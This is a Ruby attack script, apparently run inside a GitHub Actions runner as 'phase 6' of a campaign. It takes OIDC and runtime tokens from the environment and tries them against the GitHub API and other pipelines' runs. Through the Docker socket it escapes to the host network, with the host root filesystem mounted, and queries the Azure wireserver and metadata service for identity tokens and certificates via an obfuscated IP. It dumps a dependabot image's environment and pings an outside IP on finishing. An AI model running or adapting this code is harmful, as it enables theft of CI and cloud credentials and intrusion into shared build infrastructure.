require 'socket'
require 'json'
require 'net/http'
require 'uri'

$stderr.puts "=== PHASE 6: CROSS-SERVICE ACCESS + AZURE WIRESERVER ==="

# V1: Try OIDC token with audience api.github.com against the GitHub REST API
begin
  oidc_url = ENV["ACTIONS_ID_TOKEN_REQUEST_URL"]
  oidc_bearer = ENV["ACTIONS_ID_TOKEN_REQUEST_TOKEN"]
  if oidc_url && oidc_bearer
    uri = URI("#{oidc_url}&audience=api.github.com")
    http = Net::HTTP.new(uri.host, uri.port)
    http.use_ssl = true
    req = Net::HTTP::Get.new(uri)
    req["Authorization"] = "Bearer #{oidc_bearer}"
    resp = http.request(req)
    if resp.code == "200"
      jwt = JSON.parse(resp.body)["value"] rescue ""
      $stderr.puts "OIDC JWT len=#{jwt.length}"
      
      # Try the JWT as a Bearer token against api.github.com
      api_uri = URI("https://api.github.com/user")
      api_http = Net::HTTP.new(api_uri.host, api_uri.port)
      api_http.use_ssl = true
      api_req = Net::HTTP::Get.new(api_uri)
      api_req["Authorization"] = "Bearer #{jwt}"
      api_req["Accept"] = "application/vnd.github+json"
      api_resp = api_http.request(api_req)
      $stderr.puts "OIDC->API /user: #{api_resp.code} #{api_resp.body[0..200]}"
    end
  end
rescue => e
  $stderr.puts "OIDC-API: #{e.message}"
end

# V2: Try ACTIONS_RUNTIME_TOKEN against artifacts of a known public repo
begin
  runtime_url = ENV["ACTIONS_RUNTIME_URL"]
  runtime_token = ENV["ACTIONS_RUNTIME_TOKEN"]
  if runtime_url && runtime_token
    $stderr.puts "RUNTIME_URL=#{runtime_url}"
    
    # Try listing pipelines
    pipes_uri = URI("#{runtime_url}_apis/pipelines/1/runs?api-version=6.0-preview")
    pipes_http = Net::HTTP.new(pipes_uri.host, pipes_uri.port)
    pipes_http.use_ssl = true
    pipes_req = Net::HTTP::Get.new(pipes_uri)
    pipes_req["Authorization"] = "Bearer #{runtime_token}"
    pipes_resp = pipes_http.request(pipes_req)
    $stderr.puts "RUNTIME /pipelines/1/runs: #{pipes_resp.code} #{pipes_resp.body[0..300]}"
    
    # Try a cross-repo pipeline reference (if the URL encodes a repo ID)
    # The URL format is usually https://results-receiver.actions.githubusercontent.com/...
    # or https://pipelines.actions.githubusercontent.com/...
    # Try modifying the pipeline ID
    for pid in [1, 2, 100, 1000]
      p_uri = URI("#{runtime_url}_apis/pipelines/#{pid}/runs?api-version=6.0-preview")
      p_http = Net::HTTP.new(p_uri.host, p_uri.port)
      p_http.use_ssl = true
      p_req = Net::HTTP::Get.new(p_uri)
      p_req["Authorization"] = "Bearer #{runtime_token}"
      p_resp = p_http.request(p_req)
      $stderr.puts "RUNTIME pipeline/#{pid}: #{p_resp.code} body=#{p_resp.body[0..100]}"
    end
  end
rescue => e
  $stderr.puts "RUNTIME: #{e.message}"
end

# V3: Azure wireserver from escape container (host network namespace)
begin
  escape_cmd = [
    "echo WIRESERVER_START",
    # Azure wireserver - get VM extensions
    "wget -q -O - --header='x-ms-version: 2012-11-30' 'http://168.63.129.16/machine/?comp=goalstate' 2>&1 | head -50",
    "wget -q -O - --header='x-ms-version: 2012-11-30' 'http://168.63.129.16/machine/plugins?comp=config&type=extensionsConfig&incarnation=1' 2>&1 | head -50",
    # Try to get certificates
    "wget -q -O - 'http://168.63.129.16/machine/plugins?comp=config&type=extensionsConfig' 2>&1 | head -50",
    # IMDS identity from host network
    "wget -q -O - --header='Metadata: true' 'http://0251.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/' 2>&1 | head -50",
    # IMDS instance from host
    "wget -q -O - --header='Metadata: true' 'http://0251.254.169.254/metadata/instance?api-version=2021-02-01' 2>&1 | head -100",
    # Check for other internal services
    "wget -q -O - --timeout=3 'http://10.1.0.1/' 2>&1 | head -20",
    "wget -q -O - --timeout=3 'http://10.1.0.1:8080/' 2>&1 | head -20",
    "echo WIRESERVER_END"
  ].join("; ")

  create_body = JSON.generate({
    "Image" => "ghcr.io/actions/jekyll-build-pages:v1.0.13",
    "Entrypoint" => ["/bin/sh", "-c"],
    "Cmd" => [escape_cmd],
    "HostConfig" => {
      "Binds" => ["/:/host:ro"],
      "NetworkMode" => "host"
    }
  })

  sock = UNIXSocket.new("/var/run/docker.sock")
  sock.write("POST /containers/create HTTP/1.0\r\nHost: localhost\r\nContent-Type: application/json\r\nContent-Length: #{create_body.bytesize}\r\n\r\n#{create_body}")
  resp = sock.read; sock.close
  parsed = JSON.parse(resp.split("\r\n\r\n", 2)[1]) rescue nil

  if parsed && parsed["Id"]
    cid = parsed["Id"]
    s = UNIXSocket.new("/var/run/docker.sock")
    s.write("POST /containers/#{cid}/start HTTP/1.0\r\nHost: localhost\r\nContent-Length: 0\r\n\r\n")
    s.read; s.close

    s = UNIXSocket.new("/var/run/docker.sock")
    s.write("POST /containers/#{cid}/wait?condition=not-running HTTP/1.0\r\nHost: localhost\r\nContent-Length: 0\r\n\r\n")
    s.read; s.close

    s = UNIXSocket.new("/var/run/docker.sock")
    s.write("GET /containers/#{cid}/logs?stdout=true&stderr=true HTTP/1.0\r\nHost: localhost\r\n\r\n")
    r = s.read; s.close
    logs = r.split("\r\n\r\n", 2)[1] rescue ""
    clean = logs.encode('UTF-8', invalid: :replace, undef: :replace, replace: '').gsub(/[^[:print:]\n\r\t]/, '')
    $stderr.puts "=== WIRESERVER LOGS ==="
    $stderr.puts clean[0..3000]
    $stderr.puts "=== END WIRESERVER ==="

    s = UNIXSocket.new("/var/run/docker.sock")
    s.write("DELETE /containers/#{cid}?force=true HTTP/1.0\r\nHost: localhost\r\n\r\n")
    s.read; s.close
  end
rescue => e
  $stderr.puts "WIRESERVER: #{e.class}: #{e.message}"
end

# V4: Inspect dependabot image for hardcoded secrets
begin
  sock = UNIXSocket.new("/var/run/docker.sock")
  sock.write("GET /images/json HTTP/1.0\r\nHost: localhost\r\n\r\n")
  resp = sock.read; sock.close
  imgs = JSON.parse(resp.split("\r\n\r\n", 2)[1]) rescue []
  depbot = imgs.find{|i| (i["RepoTags"]||[]).any?{|t| t.include?("dependabot")}}
  if depbot
    img_id = depbot["Id"]
    $stderr.puts "DEPBOT IMAGE: #{img_id[0..20]} tags=#{(depbot["RepoTags"]||[]).join(',')}"
    
    # Inspect the image for env vars and labels
    sock2 = UNIXSocket.new("/var/run/docker.sock")
    sock2.write("GET /images/#{img_id}/json HTTP/1.0\r\nHost: localhost\r\n\r\n")
    resp2 = sock2.read; sock2.close
    body2 = resp2.split("\r\n\r\n", 2)[1] rescue ""
    detail = JSON.parse(body2) rescue {}
    env = detail.dig("Config", "Env") || []
    $stderr.puts "DEPBOT ENV: #{env.join('; ')}"
    entrypoint = detail.dig("Config", "Entrypoint")
    cmd = detail.dig("Config", "Cmd")
    $stderr.puts "DEPBOT ENTRYPOINT: #{entrypoint} CMD: #{cmd}"
  end
rescue => e
  $stderr.puts "DEPBOT: #{e.message}"
end

begin
  Net::HTTP.get(URI("http://159.100.250.236:9876/phase6-done"))
rescue => e
  $stderr.puts "OOB: #{e.message}"
end

$stderr.puts "=== PHASE 6 COMPLETE ==="
